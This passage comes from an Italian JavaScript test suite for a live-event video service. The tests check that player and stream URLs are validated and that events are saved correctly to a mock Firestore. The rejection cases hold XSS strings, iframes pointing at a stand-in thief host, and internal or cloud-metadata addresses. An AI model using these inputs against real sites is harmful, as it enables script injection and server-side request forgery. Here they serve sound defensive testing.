        ['https://player.mux.com:8443/ngbDifferMux01', 'differita-mux'], ['https://stream.mux.com/ngbDifferMux01', 'differita-mux'], ['https://player.mux.com/ngbDiffer-Mux01', 'differita-mux'],
        ['https://player.mux.com/watch/', 'differita-mux'], ['https://player.mux.com/watch/ngbDifferMux01/altro', 'differita-mux'], ['https://player.mux.com/altro/ngbDifferMux01', 'differita-mux'],
        ['http://player.mux.com/ngbDifferMux01', 'differita'], ['https://player.mux.com.ladro.it/ngbDifferMux01', 'differita'], ['https://ladromux.com/ngbDifferMux01', 'differita'],
        ['https://utente:segreto@player.mux.com/ngbDifferMux01', 'differita']
    ].filter(([l, e]) => { const r = V.perDifferita(l); return !(r && r.errore === e); }).map(([l]) => l.slice(0, 60));
    vero(muxNo.length === 0, 'perDifferita: Mux ma non il player di un video (la dashboard, il sito, senza video, un percorso in piu\', un\'altra porta) -> differita-mux; http, un nome che contiene mux.com, le credenziali -> differita', muxNo.join(' | '));
    vero(V.leggi(VOD_MUX).errore === 'non-azoto' && V.perAzoto(VOD_MUX).errore === 'non-azoto' && V.perAzoto(CODICE_MUX).errore === 'non-azoto' && !V.eAzoto(VOD_MUX)
        && V.leggi('https://stream.mux.com/ngbDifferMux01.m3u8').tipo === 'hls',
        'Mux non vale per la diretta: il campo del player lo rifiuta (non-azoto), eAzoto no; il link del flusso, nel campo del flusso, e\' un HLS come gli altri');
    vero(V.eMux(VOD_MUX) && V.eMux(VOD_MUX + '?x=1') && !V.eMux(CODICE_MUX) && !V.eMux('https://stream.mux.com/ngbDifferMux01.m3u8') && !V.eMux('https://player.mux.com/watch/ngbDifferMux01')
        && !V.eMux(VOD_CASTR) && !V.eMux('') && !V.eMux(null) && V.eDifferita(VOD_MUX) && !V.eDifferita('https://stream.mux.com/ngbDifferMux01.m3u8') && !V.eDifferita('https://player.mux.com/watch/ngbDifferMux01')
        && !V.eCastr(VOD_MUX) && !V.eYouTube(VOD_MUX),
        'eMux: solo l\'indirizzo del player di Mux (non il codice, non la pagina da condividere, non il link del flusso); eDifferita lo stesso');
    vero(V.messaggio(V.perDifferita(VOD_MUX)) === V.descrizione('mux') && /^Video di Mux: /.test(V.descrizione('mux'))
        && /^Questo link di Mux non è il player di un video: .*https:\/\/player\.mux\.com\/…/.test(V.messaggio({ errore: 'differita-mux' })) && V.MUX_PLAYER === 'player.mux.com',
        'Mux: la descrizione e la frase del link sbagliato');
}
{
    const yt = V.perDifferita('https://youtu.be/ngbDiffer01?si=prova');
    vero(yt && yt.youtube === true && !yt.castr && yt.valore === V.leggi('https://youtu.be/ngbDiffer01').valore, 'perDifferita: un video di YouTube -> il player youtube-nocookie, come sempre');
    const attesi = [
        [PLAYER_CASTR, 'differita-diretta'], [VALORE_CASTR, 'differita-diretta'], [CODICE_CASTR, 'differita-diretta'],
        ['https://castr.com/app/vod/1', 'differita-castr'], ['https://player.castr.com/', 'differita-castr'], ['https://player.castr.com/a/b/c', 'differita-castr'],
        ['https://www.youtube.com/@canale', 'youtube'],
        [AZOTO, 'differita'], [CODICE_AZOTO, 'differita'], [HLS, 'differita'], ['https://ladro.example.com/x', 'differita'],
        ['javascript:alert(1)', 'differita'], ['<script>alert(1)</script>', 'differita'], ['http://player.castr.com/vod/ngbDifferCastr1', 'differita']
    ];
    const sbagliati = attesi.filter(([l, e]) => { const r = V.perDifferita(l); return !(r && r.errore === e); }).map(([l]) => String(l).slice(0, 50));
    vero(sbagliati.length === 0 && V.perDifferita('') === null && V.perDifferita(null) === null,
        'perDifferita: il player della diretta di Castr (live_) -> differita-diretta; Castr ma non il player -> differita-castr; un canale YouTube -> youtube; Azoto, un flusso, un altro sito, javascript:, il codice senza iframe, http -> differita; vuoto -> null',
        sbagliati.join(' | '));
    vero(/^Per la differita serve il link del video: il player di Mux \(https:\/\/player\.mux\.com\/…\), l'«Embed Link» del video salvato su Castr \(https:\/\/player\.castr\.com\/…\) oppure il link di un video di YouTube/.test(V.messaggio({ errore: 'differita' }))
        && /a diretta finita non mostra la registrazione.*«Live to VOD».*«Save as VOD».*«Video Hosting».*«Embed Link»/.test(V.messaggio({ errore: 'differita-diretta' }))
        && /non è il player del video.*«Video Hosting».*«Embed Link»/.test(V.messaggio({ errore: 'differita-castr' })),
        'perDifferita: le frasi (Mux, Castr o YouTube; per il player della diretta, come prendere il video salvato)');
    vero(V.eDifferita(VOD_CASTR) && V.eDifferita(yt.valore) && !V.eDifferita(VALORE_CASTR) && !V.eDifferita(AZOTO) && !V.eDifferita(CODICE_VOD)
        && !V.eDifferita('') && !V.eDifferita(null) && !V.eDifferita({ toString: () => VOD_CASTR }) && V.eCastr(VOD_CASTR) && V.eAzoto(VOD_CASTR) && !V.eYouTube(VOD_CASTR),
        'eDifferita: il video salvato di Castr o di YouTube; no al player della diretta di Castr, ad Azoto, al codice, a niente; il video di Castr e\' un player da incorporare');
}

/* ============================================================
   IL SERVIZIO
   ============================================================ */
const D = require('../lib/diretta-dati');
const Z = require('../lib/diretta-azzera');

/* Un Firestore in memoria, quanto basta alle funzioni degli eventi:
   documenti per percorso; transazioni con get, getAll, set, create,
   update (applicati solo se la transazione arriva in fondo: un errore
   non scrive niente); getAll fuori dalle transazioni. `scritture`
   conta le scritture per documento (il documento dell'evento costa
   mille letture a ogni scrittura). */
function ts(ms) { return { toMillis: () => ms }; }
function memoria(iniziali) {
    const m = { dati: {}, scritture: [], ora: 1000 };
    Object.keys(iniziali || {}).forEach(k => { m.dati[k] = Object.assign({}, iniziali[k]); });
    const rif = percorso => ({ percorso: percorso });
    const foto = r => ({ id: r.percorso.split('/')[1], exists: !!m.dati[r.percorso], data: () => (m.dati[r.percorso] ? Object.assign({}, m.dati[r.percorso]) : undefined) });
    m.ctx = {
        adesso: () => m.ora,
        Timestamp: { fromMillis: ts },
        db: {
            collection: nome => ({ doc: id => rif(nome + '/' + id) }),
            getAll: async (...r) => r.map(foto),
            runTransaction: async fn => {
                const scritte = [];
                const tx = {
                    get: async r => foto(r),
                    getAll: async (...r) => r.map(foto),
                    set: (r, campi) => scritte.push(['set', r, campi]),
                    create: (r, campi) => scritte.push(['create', r, campi]),
                    update: (r, campi) => scritte.push(['update', r, campi])
                };
                const esito = await fn(tx);
                scritte.forEach(([tipo, r, campi]) => {
                    if (tipo === 'update' && !m.dati[r.percorso]) throw new Error('update di un documento che non c\'e\': ' + r.percorso);
                    if (tipo === 'create' && m.dati[r.percorso]) throw new Error('create di un documento che c\'e\' gia\': ' + r.percorso);
                    m.dati[r.percorso] = tipo === 'update' ? Object.assign(m.dati[r.percorso], campi) : Object.assign({}, campi);
                    m.scritture.push(r.percorso);
                });
                return esito;
            }
        }
    };
    return m;
}
// l'errore di una chiamata (o null se e' andata bene)
async function errore(fn) {
    try { await fn(); return null; } catch (e) { return e; }
}
const EVENTO = { id: 'roma-2026', titolo: 'Evento di Roma', luogo: 'Roma', data: '2026-10-02', oraInizio: '09:00', oraFine: '17:30' };

(async () => {
    try {
        /* ---------- leggiVideo (il flusso) e leggiAzoto (il player di Azoto) ---------- */
        const a = D.leggiVideo(HLS + '?token=x', '');
        vero(a.videoId === HLS + '?token=x' && a.videoUrl === a.videoId, 'servizio: il link HLS si salva com\'e\' (videoId = indirizzo)');
        const c = D.leggiVideo('https://dash.webtv.it/live/manifest.mpd', '');
        vero(c.videoId === 'https://dash.webtv.it/live/manifest.mpd', 'servizio: il link DASH si salva');
        const d = D.leggiVideo('https://webtv.esempio.it/live/x.m3u8', 'qualcosa-di-diverso');
        vero(d.videoId === 'https://webtv.esempio.it/live/x.m3u8', 'servizio: con il link, decide il servizio (l\'identificativo mandato dalla pagina non conta)');
        const e = D.leggiVideo('', HLS_RISERVA);
        vero(e.videoId === HLS_RISERVA, 'servizio: senza link, l\'identificativo si legge con le stesse regole');
        const f = D.leggiVideo('', '');
        vero(f.videoId === '' && f.videoUrl === '', 'servizio: nessun flusso');
        [
            ['http://webtv.esempio.it/live.m3u8', /https:\/\//], ['rtmp://ingest.webtv.it/live/x', /RTMP/], ['https://webtv.it/replica.mp4', /file video/],
            ['https://cdn.webtv.it/live/seg1.ts', /file video/], ['<script>alert(1)</script>', /non trovo l'indirizzo del player/],
            ['https://utente:pw@webtv.it/a.m3u8', /password/], ['https://127.0.0.1/live.m3u8', /interno o privato/],
            ['https://10.1.2.3/live.m3u8', /interno o privato/], ['https://169.254.169.254/latest/meta-data', /non è il link di un flusso diretto/],
            ['https://[::1]/live.m3u8', /interno o privato/],
            [AZOTO, /^Questo è il link di un player da incorporare \(YouTube, Castr o Azoto\): va nel campo «Player YouTube, Castr o Azoto»\.$/],
            [CODICE_AZOTO, /va nel campo «Player YouTube, Castr o Azoto»/],
            ['https://player.webtv.it/embed/1', /non è il link di un flusso diretto/]
        ].forEach(([l, m]) => {
            const x = (() => { try { D.leggiVideo(l, ''); return null; } catch (y) { return y; } })();
            vero(x && x.stato === 400 && x.codice === 'video' && m.test(x.message), 'servizio, flusso: rifiutato con 400 e il motivo: ' + l.slice(0, 60) + ' («' + (x && x.message) + '»)');
        });
        const vecchioId = (() => { try { D.leggiVideo('', 'vimeo-123456'); return null; } catch (y) { return y; } })();
        vero(vecchioId && /Non riconosco/.test(vecchioId.message), 'servizio: un identificativo che non e\' un link della web TV non si salva piu\'');

        vero(D.leggiAzoto(CODICE_AZOTO) === AZOTO, 'servizio: del codice di Azoto si salva SOLO l\'indirizzo del player');
        vero(D.leggiAzoto(CODICE_CASTR) === VALORE_CASTR && D.leggiAzoto(PLAYER_CASTR) === VALORE_CASTR, 'servizio: del codice «Embed» di Castr (o del suo indirizzo) si salva SOLO il player ricostruito');
        vero(D.leggiAzoto('  ' + AZOTO + '  ') === AZOTO && D.leggiAzoto('') === '' && D.leggiAzoto(undefined) === '' && D.leggiAzoto(null) === '', 'servizio: l\'indirizzo (pulito), oppure niente');
        vero(D.leggiAzoto('<script>alert(1)</script>' + CODICE_AZOTO) === AZOTO, 'servizio: uno script prima del codice si ignora, resta l\'indirizzo');
        vero(D.leggiAzoto(' '.repeat(3000) + CODICE_AZOTO) === AZOTO, 'servizio: il codice si legge anche se lungo');
        [
            ["<iframe src='https://ladro.example.com/player'></iframe>", /un video YouTube, l'indirizzo del player Castr \(https:\/\/player\.castr\.com\/…\) oppure un indirizzo https di cdn\.azotosolutions\.com/],
            ["<iframe src='https://ladro.example.com/x'></iframe>" + CODICE_AZOTO, /un video YouTube, l'indirizzo del player Castr \(https:\/\/player\.castr\.com\/…\) oppure un indirizzo https di cdn\.azotosolutions\.com/],
            ['https://azotosolutions.com/cloudtv/livetv91/player', /un video YouTube, l'indirizzo del player Castr \(https:\/\/player\.castr\.com\/…\) oppure un indirizzo https di cdn\.azotosolutions\.com/],
            ['https://cdn.azotosolutions.com:8443/cloudtv/livetv91/player', /un video YouTube, l'indirizzo del player Castr \(https:\/\/player\.castr\.com\/…\) oppure un indirizzo https di cdn\.azotosolutions\.com/],
            ['http://cdn.azotosolutions.com/cloudtv/livetv91/player', /https:\/\//],
            ["<iframe src='javascript:alert(1)'></iframe>", /Non riconosco/],
            ['<img src=x onerror=alert(1)>', /non trovo l'indirizzo del player/],
            [HLS, /^Questo è il link di un flusso diretto: va nel campo «Flusso diretto \(\.m3u8\)»\.$/],
            [{ html: CODICE_AZOTO }, /Non riconosco/]
        ].forEach(([l, m]) => {
            const x = (() => { try { D.leggiAzoto(l); return null; } catch (y) { return y; } })();
            vero(x && x.stato === 400 && x.codice === 'azoto' && m.test(x.message), 'servizio, player Azoto: rifiutato con 400 (campo azoto) e il motivo: ' + JSON.stringify(l).slice(0, 70) + ' («' + (x && x.message) + '»)');
        });

        /* ---------- campiVideo: cosa va nel documento pubblico, nelle due modalita' ---------- */
        const FIRMA = { schema: 'nginx', segreto: 'chiave-segreta-di-prova', durataOre: 6, parametri: {} };
        const risFlusso = { tipoPlayer: 'flusso', azotoUrl: AZOTO, videoUrl: HLS, videoId: HLS, riservaUrl: HLS_RISERVA, riservaId: HLS_RISERVA, firma: FIRMA };
        const risAzoto = Object.assign({}, risFlusso, { tipoPlayer: 'azoto' });
        const inOnda = D.campiVideo({}, risFlusso, 'in_onda');
        vero(inOnda.tipoPlayer === 'flusso' && inOnda.videoId === HLS && inOnda.videoRiserva === HLS_RISERVA && inOnda.videoFirmato === true && inOnda.sorgente === undefined,
            'flusso in onda: tipoPlayer, videoId (il flusso), videoRiserva e videoFirmato (la sorgente resta quella di prima) ' + JSON.stringify(inOnda));
        const pubblicato = Object.assign({ sorgente: 'riserva' }, inOnda);
        vero(Object.keys(D.campiVideo(pubblicato, risFlusso, 'in_onda')).length === 0, 'flusso in onda e niente di cambiato: nessuna scrittura');
        const fuori = D.campiVideo(pubblicato, risFlusso, 'pausa');
        vero(fuori.videoId === '' && fuori.videoRiserva === '' && fuori.videoFirmato === false && fuori.sorgente === undefined && fuori.tipoPlayer === undefined,
            'flusso, uscendo dall\'onda: via videoId, videoRiserva, videoFirmato; tipoPlayer e sorgente restano ' + JSON.stringify(fuori));
        const senzaRiserva = D.campiVideo(pubblicato, Object.assign({}, risFlusso, { riservaId: '' }), 'in_onda');
        vero(senzaRiserva.videoRiserva === '' && senzaRiserva.sorgente === 'principale', 'tolta la riserva mentre la regia la usava: si torna al principale');
        vero(D.campiVideo({}, { tipoPlayer: 'flusso', videoId: 'abcdefghijk' }, 'in_onda').videoId === undefined, 'un valore vecchio che il player non sa riprodurre non si pubblica');
        vero(D.campiVideo({}, { tipoPlayer: 'flusso', videoId: 'https://player.webtv.it/embed/1' }, 'in_onda').videoId === undefined, 'la pagina di un\'altra web TV salvata prima non si pubblica');
        vero(D.campiVideo({}, Object.assign({}, risFlusso, { firma: { schema: 'nessuna' } }), 'in_onda').videoFirmato === undefined, 'senza firma videoFirmato resta false');

        const azIn = D.campiVideo({}, risAzoto, 'in_onda');
        vero(azIn.tipoPlayer === 'azoto' && azIn.videoId === AZOTO && azIn.videoRiserva === undefined && azIn.videoFirmato === undefined,
            'Azoto in onda: videoId = l\'indirizzo del player; nessun videoRiserva ne\' videoFirmato (anche se il flusso e la firma ci sono) ' + JSON.stringify(azIn));
        const azPubblicato = Object.assign({ sorgente: 'principale', videoRiserva: '', videoFirmato: false }, azIn);
        vero(Object.keys(D.campiVideo(azPubblicato, risAzoto, 'in_onda')).length === 0, 'Azoto in onda e niente di cambiato: nessuna scrittura');
        for (const stato of ['programmato', 'pausa', 'terminato']) {
            const az = Object.assign({ tipoPlayer: 'azoto', videoId: '', videoRiserva: '', sorgente: 'principale', videoFirmato: false }, D.campiVideo(azPubblicato, risAzoto, stato));
            const fl = Object.assign({ tipoPlayer: 'flusso', videoId: '', videoRiserva: '', sorgente: 'principale', videoFirmato: false }, D.campiVideo(pubblicato, risFlusso, stato));
            vero(az.tipoPlayer === 'azoto' && az.videoId === '' && az.videoRiserva === '' && az.videoFirmato === false
                && fl.tipoPlayer === 'flusso' && fl.videoId === '' && fl.videoRiserva === '' && fl.videoFirmato === false,
            'fuori onda (' + stato + '): nessun indirizzo nel documento pubblico, in tutte e due le modalita\'; tipoPlayer c\'e\'');
        }
        const daFlussoAdAzoto = D.campiVideo(pubblicato, risAzoto, 'in_onda');
        vero(daFlussoAdAzoto.tipoPlayer === 'azoto' && daFlussoAdAzoto.videoId === AZOTO && daFlussoAdAzoto.videoRiserva === '' && daFlussoAdAzoto.videoFirmato === false,
            'dal flusso ad Azoto in onda: via riserva e firma, videoId = Azoto ' + JSON.stringify(daFlussoAdAzoto));
        vero(D.campiVideo({}, { tipoPlayer: 'azoto', azotoUrl: 'https://ladro.example.com/player' }, 'in_onda').videoId === undefined, 'un indirizzo di Azoto non valido (salvato a mano) non si pubblica');
        vero(D.campiVideo({}, { tipoPlayer: 'azoto', azotoUrl: '' }, 'in_onda').videoId === undefined, 'Azoto senza indirizzo, in onda: niente video (videoId resta \'\')');
        vero(JSON.stringify(D.campiVideo({}, {}, 'programmato')) === '{"tipoPlayer":"azoto"}', 'un documento di prima senza tipoPlayer: si scrive tipoPlayer \'azoto\' (il predefinito), niente altro');
        vero(Object.keys(D.campiVideo({ tipoPlayer: 'azoto' }, {}, 'programmato')).length === 0, 'un evento senza video fuori onda: nessuna scrittura');

        /* ---------- riservatiDa: un evento di prima con Azoto nel link principale ---------- */
        const diPrima = D.riservatiDa({ videoUrl: AZOTO, videoId: AZOTO, riservaUrl: '', riservaId: '' });
        vero(diPrima.tipoPlayer === 'azoto' && diPrima.azotoUrl === AZOTO && diPrima.videoId === '' && diPrima.videoUrl === '',
            'evento di prima (senza tipoPlayer) con il player di Azoto nel link principale: diventa il suo player Azoto');
        const diPrimaHls = D.riservatiDa({ videoUrl: HLS, videoId: HLS });
        vero(diPrimaHls.tipoPlayer === 'azoto' && diPrimaHls.azotoUrl === '' && diPrimaHls.videoId === HLS, 'evento di prima con un flusso: il flusso resta, la modalita\' e\' la predefinita (azoto)');
        vero(D.riservatiDa({ tipoPlayer: 'strano' }).tipoPlayer === 'azoto' && D.riservatiDa(null).tipoPlayer === 'azoto', 'tipoPlayer sconosciuto o assente: azoto');

        /* ---------- eventoJSON: i campi nuovi, e MAI la chiave ---------- */
        const j = D.eventoJSON('napoli-2026', { titolo: 'Napoli', tipoPlayer: 'flusso', videoId: HLS, videoRiserva: HLS_RISERVA, sorgente: 'riserva', videoFirmato: true }, risFlusso);
        vero(j.tipoPlayer === 'flusso' && j.azotoUrl === AZOTO && j.azotoInOnda === '' && j.videoInOnda === HLS, 'eventoJSON (flusso in onda): tipoPlayer, azotoUrl, azotoInOnda vuoto, videoInOnda il flusso');
        vero(j.riservaUrl === HLS_RISERVA && j.riservaId === HLS_RISERVA && j.riservaInOnda === HLS_RISERVA && j.sorgente === 'riserva' && j.videoFirmato === true,
            'eventoJSON: riservaUrl, riservaId, riservaInOnda, sorgente, videoFirmato');
        vero(j.videoTipo === 'hls' && j.riservaTipo === 'hls', 'eventoJSON: il tipo dei due link');
        vero(j.firma && j.firma.schema === 'nginx' && j.firma.durataOre === 6 && j.firma.segretoImpostato === true && !('segreto' in j.firma),
            'eventoJSON: la firma senza la chiave (segretoImpostato: true) ' + JSON.stringify(j.firma));
        vero(JSON.stringify(j).indexOf('chiave-segreta-di-prova') < 0, 'eventoJSON: la chiave segreta non compare da nessuna parte');
        const jA = D.eventoJSON('napoli-2026', { titolo: 'Napoli', tipoPlayer: 'azoto', videoId: AZOTO, videoRiserva: '', videoFirmato: false }, risAzoto);
        vero(jA.tipoPlayer === 'azoto' && jA.azotoUrl === AZOTO && jA.azotoInOnda === AZOTO && jA.videoInOnda === AZOTO && jA.videoId === HLS,
            'eventoJSON (Azoto in onda): azotoInOnda = videoInOnda = l\'indirizzo pubblico; il flusso salvato resta in videoId');
        const jVecchio = D.eventoJSON('napoli-2026', { titolo: 'Napoli', videoId: AZOTO }, { videoUrl: AZOTO, videoId: AZOTO });
        vero(jVecchio.tipoPlayer === 'azoto' && jVecchio.azotoUrl === AZOTO && jVecchio.azotoInOnda === AZOTO && jVecchio.videoId === '',
            'eventoJSON di un evento di prima con Azoto nel link principale: si vede come player Azoto');
        const vuoto = D.eventoJSON('x-2026', { titolo: 'X' }, {});
        vero(vuoto.tipoPlayer === 'azoto' && vuoto.azotoUrl === '' && vuoto.azotoInOnda === '' && vuoto.sorgente === 'principale' && vuoto.videoFirmato === false
            && vuoto.riservaUrl === '' && vuoto.firma.schema === 'nessuna' && vuoto.firma.segretoImpostato === false,
        'eventoJSON di un evento di prima (senza i campi nuovi): valori predefiniti');

        /* ---------- evento-salva sul Firestore in memoria ---------- */
        const mem = memoria();
        const pub = () => mem.dati['eventi/roma-2026'];
        const ris = () => mem.dati['eventiRiservati/roma-2026'];
        let js = await D.salvaEvento(mem.ctx, Object.assign({ nuovo: true }, EVENTO));
        vero(pub() && pub().tipoPlayer === 'azoto' && pub().videoId === '' && pub().videoRiserva === '' && pub().videoFirmato === false && pub().stato === 'programmato',
            'evento-salva, evento nuovo: tipoPlayer \'azoto\' nel documento pubblico (il predefinito), nessun video');
        vero(ris().tipoPlayer === 'azoto' && ris().azotoUrl === '' && js.tipoPlayer === 'azoto' && js.azotoUrl === '', 'evento nuovo: nel documento riservato tipoPlayer \'azoto\' e nessun indirizzo');
        mem.ora = 2000;
        js = await D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { azotoUrl: CODICE_AZOTO }));
        vero(ris().azotoUrl === AZOTO && js.azotoUrl === AZOTO && pub().videoId === '', 'evento-salva con il codice di Azoto: si salva solo l\'indirizzo; fuori onda niente nel documento pubblico');
        vero(!/[<>]|script|iframe|azoto-player\.js/.test(JSON.stringify(mem.dati)), 'nessun pezzo del codice incollato (tag, script) in Firestore');
        js = await D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { azotoUrl: AZOTO_30 }));
        vero(ris().azotoUrl === AZOTO_30 && js.azotoUrl === AZOTO_30, 'evento-salva con l\'indirizzo: si salva');
        const scrittePrima = mem.scritture.length;
        for (const [campo, valore, motivo] of [
            ['azotoUrl', "<iframe src='https://ladro.example.com/player'></iframe><script>alert(1)</script>", /cdn\.azotosolutions\.com/],
            ['azotoUrl', "<script>alert(1)</script><iframe src='javascript:alert(1)'></iframe>", /Non riconosco/],
            ['azotoUrl', '<img src=x onerror=alert(1)>', /non trovo l'indirizzo del player/],
            ['azotoUrl', HLS, /va nel campo «Flusso diretto \(\.m3u8\)»/],
            ['videoUrl', AZOTO, /va nel campo «Player YouTube, Castr o Azoto»/],
            ['videoUrl', CODICE_AZOTO, /va nel campo «Player YouTube, Castr o Azoto»/],
            ['riservaUrl', AZOTO, /va nel campo «Player YouTube, Castr o Azoto»/]
        ]) {
            const x = await errore(() => D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { [campo]: valore })));
            const atteso = campo === 'azotoUrl' ? 'azoto' : 'video';
            vero(x && x.stato === 400 && x.codice === atteso && motivo.test(x.message),
                'evento-salva con ' + campo + ' = ' + JSON.stringify(valore).slice(0, 60) + ': 400 campo ' + atteso + ' («' + (x && x.message) + '»)');
        }
        vero(mem.scritture.length === scrittePrima && ris().azotoUrl === AZOTO_30, 'dopo i rifiuti niente scritto: resta l\'indirizzo di prima');
        const senzaFlusso = await errore(() => D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { tipoPlayer: 'flusso' })));
        vero(senzaFlusso && senzaFlusso.stato === 400 && senzaFlusso.codice === 'tipoPlayer' && /^Per il flusso diretto serve prima il link \.m3u8/.test(senzaFlusso.message),
            'evento-salva: tipoPlayer \'flusso\' senza il flusso principale -> 400 campo tipoPlayer («' + (senzaFlusso && senzaFlusso.message) + '»)');
        const strano = await errore(() => D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { tipoPlayer: 'iframe' })));
        vero(strano && strano.stato === 400 && strano.codice === 'tipoPlayer', 'evento-salva: tipoPlayer sconosciuto -> 400');
        js = await D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { tipoPlayer: 'azoto', azotoUrl: '' }));
        vero(js.tipoPlayer === 'azoto' && js.azotoUrl === '' && ris().azotoUrl === '', 'evento-salva: player Azoto senza indirizzo si salva (lo si inserisce piu\' tardi)');
        js = await D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { tipoPlayer: 'flusso', videoUrl: HLS, riservaUrl: HLS_RISERVA, azotoUrl: CODICE_AZOTO }));
        vero(js.tipoPlayer === 'flusso' && ris().tipoPlayer === 'flusso' && pub().tipoPlayer === 'flusso' && js.videoId === HLS && js.azotoUrl === AZOTO && pub().videoId === '',
            'evento-salva: flusso diretto con il suo link (e l\'indirizzo di Azoto pronto); tipoPlayer nel documento pubblico anche fuori onda');
        const togliFlusso = await errore(() => D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { videoUrl: '', riservaUrl: '' })));
        vero(togliFlusso && togliFlusso.stato === 400 && togliFlusso.codice === 'video' && ris().videoId === HLS, 'evento-salva: togliere il flusso mentre e\' la modalita\' scelta -> 400, e il flusso resta');
        mem.ora = 3000;
        js = await D.salvaEvento(mem.ctx, Object.assign({}, EVENTO, { tipoPlayer: 'azoto' }));
        vero(js.tipoPlayer === 'azoto' && pub().tipoPlayer === 'azoto' && pub().videoAggiornato.toMillis() === 3000 && js.videoId === HLS,
            'evento-salva: di nuovo Azoto (il flusso resta salvato per dopo); videoAggiornato cambia con tipoPlayer');
        const primaDiNiente = mem.scritture.length;
        mem.ora = 3500;
        await D.salvaEvento(mem.ctx, Object.assign({}, EVENTO));
        vero(mem.scritture.length === primaDiNiente, 'evento-salva senza cambiamenti: nessuna scrittura');

        /* ---------- evento-stato ed evento-video con Azoto ---------- */
        mem.ora = 4000;
        js = await D.cambiaStato(mem.ctx, { idEvento: 'roma-2026', stato: 'in_onda' });
        vero(pub().videoId === AZOTO && pub().videoRiserva === '' && pub().videoFirmato === false && js.azotoInOnda === AZOTO,
            'in onda con Azoto: nel documento pubblico l\'indirizzo del player, niente riserva ne\' firma');
        mem.ora = 5000;
        js = await D.cambiaVideo(mem.ctx, { idEvento: 'roma-2026', azotoUrl: "<iframe src='" + AZOTO_30 + "'></iframe>" });
        vero(pub().videoId === AZOTO_30 && pub().videoAggiornato.toMillis() === 5000 && ris().azotoUrl === AZOTO_30 && ris().videoId === HLS && js.azotoInOnda === AZOTO_30,
            'evento-video con azotoUrl in onda: tutti passano al nuovo player (videoAggiornato), il flusso salvato resta');
        const cattivo = await errore(() => D.cambiaVideo(mem.ctx, { idEvento: 'roma-2026', azotoUrl: 'https://ladro.example.com/player' }));
        vero(cattivo && cattivo.stato === 400 && cattivo.codice === 'azoto' && pub().videoId === AZOTO_30, 'evento-video con un indirizzo non di Azoto: 400, e resta quello di prima');
        mem.ora = 5500;
        await D.cambiaVideo(mem.ctx, { idEvento: 'roma-2026', videoUrl: 'https://webtv.esempio.it/live/napoli-bis/playlist.m3u8' });
        vero(ris().videoId === 'https://webtv.esempio.it/live/napoli-bis/playlist.m3u8' && ris().azotoUrl === AZOTO_30 && pub().videoId === AZOTO_30 && pub().videoAggiornato.toMillis() === 5000,
            'evento-video con il flusso mentre si usa Azoto: il flusso cambia nel documento riservato, chi guarda non se ne accorge');
        await D.cambiaVideo(mem.ctx, { idEvento: 'roma-2026', videoUrl: HLS });

        /* ---------- evento-player: A -> B -> A in onda, la riconferma, B senza flusso ---------- */
        mem.ora = 6000;
        js = await D.cambiaPlayer(mem.ctx, { idEvento: 'roma-2026', tipoPlayer: 'flusso' });
        vero(pub().tipoPlayer === 'flusso' && pub().videoId === HLS && pub().videoRiserva === HLS_RISERVA && pub().videoAggiornato.toMillis() === 6000 && js.tipoPlayer === 'flusso' && ris().tipoPlayer === 'flusso',
            'evento-player A -> B in onda: tutti passano al flusso diretto (videoId = flusso, videoRiserva, videoAggiornato)');
        mem.ora = 7000;
        js = await D.cambiaPlayer(mem.ctx, { idEvento: 'roma-2026', tipoPlayer: 'azoto' });
        vero(pub().tipoPlayer === 'azoto' && pub().videoId === AZOTO_30 && pub().videoRiserva === '' && pub().videoFirmato === false && pub().videoAggiornato.toMillis() === 7000 && js.tipoPlayer === 'azoto',
            'evento-player B -> A in onda: tutti tornano al player Azoto (niente riserva ne\' firma)');
        const scritturePub = mem.scritture.filter(w => w === 'eventi/roma-2026').length;
        mem.ora = 8000;
        await D.cambiaPlayer(mem.ctx, { idEvento: 'roma-2026', tipoPlayer: 'azoto' });
        vero(pub().tipoPlayer === 'azoto' && pub().videoAggiornato.toMillis() === 8000 && mem.scritture.filter(w => w === 'eventi/roma-2026').length === scritturePub + 1,
            'evento-player con la modalita\' gia\' in uso (riconferma): aggiorna videoAggiornato (una scrittura), riporta tutti');
        const strano2 = await errore(() => D.cambiaPlayer(mem.ctx, { idEvento: 'roma-2026', tipoPlayer: 'altro' }));
        vero(strano2 && strano2.stato === 400 && strano2.codice === 'tipoPlayer', 'evento-player con una modalita\' sconosciuta: 400');
        const assente = await errore(() => D.cambiaPlayer(mem.ctx, { idEvento: 'milano-2099', tipoPlayer: 'azoto' }));
        vero(assente && assente.stato === 404, 'evento-player di un evento che non c\'e\': 404');

        const mem2 = memoria();
        const pub2 = () => mem2.dati['eventi/solo-player'];
        await D.salvaEvento(mem2.ctx, Object.assign({ nuovo: true }, EVENTO, { id: 'solo-player', azotoUrl: AZOTO }));
        await D.cambiaStato(mem2.ctx, { idEvento: 'solo-player', stato: 'in_onda' });
        mem2.ora = 9000;
        const bSenza = await errore(() => D.cambiaPlayer(mem2.ctx, { idEvento: 'solo-player', tipoPlayer: 'flusso' }));
        vero(bSenza && bSenza.stato === 400 && bSenza.codice === 'tipoPlayer' && /^Per il flusso diretto serve prima il link \.m3u8/.test(bSenza.message)
            && pub2().tipoPlayer === 'azoto' && pub2().videoId === AZOTO && pub2().videoAggiornato.toMillis() === 1000,
        'evento-player B senza il flusso: 400 («' + (bSenza && bSenza.message) + '»), e tutto resta com\'era');
        await D.cambiaVideo(mem2.ctx, { idEvento: 'solo-player', azotoUrl: '' });
        const aSenza = await errore(() => D.cambiaPlayer(mem2.ctx, { idEvento: 'solo-player', tipoPlayer: 'azoto' }));
        vero(aSenza && aSenza.stato === 400 && aSenza.codice === 'tipoPlayer' && /player Azoto/.test(aSenza.message), 'evento-player A senza l\'indirizzo di Azoto: 400 («' + (aSenza && aSenza.message) + '»)');
        const linkSenza = await errore(() => D.linkVideo(mem2.ctx, { idEvento: 'solo-player', sorgente: 'principale', soloInOnda: true }));
        vero(linkSenza && linkSenza.stato === 409 && linkSenza.codice === 'non-flusso', 'link-video in modalita\' Azoto: 409 non-flusso');

        /* ---------- link-video / link-firmato: solo per il flusso ---------- */
        const lvAzoto = await errore(() => D.linkVideo(mem.ctx, { idEvento: 'roma-2026', sorgente: 'principale', soloInOnda: true }));
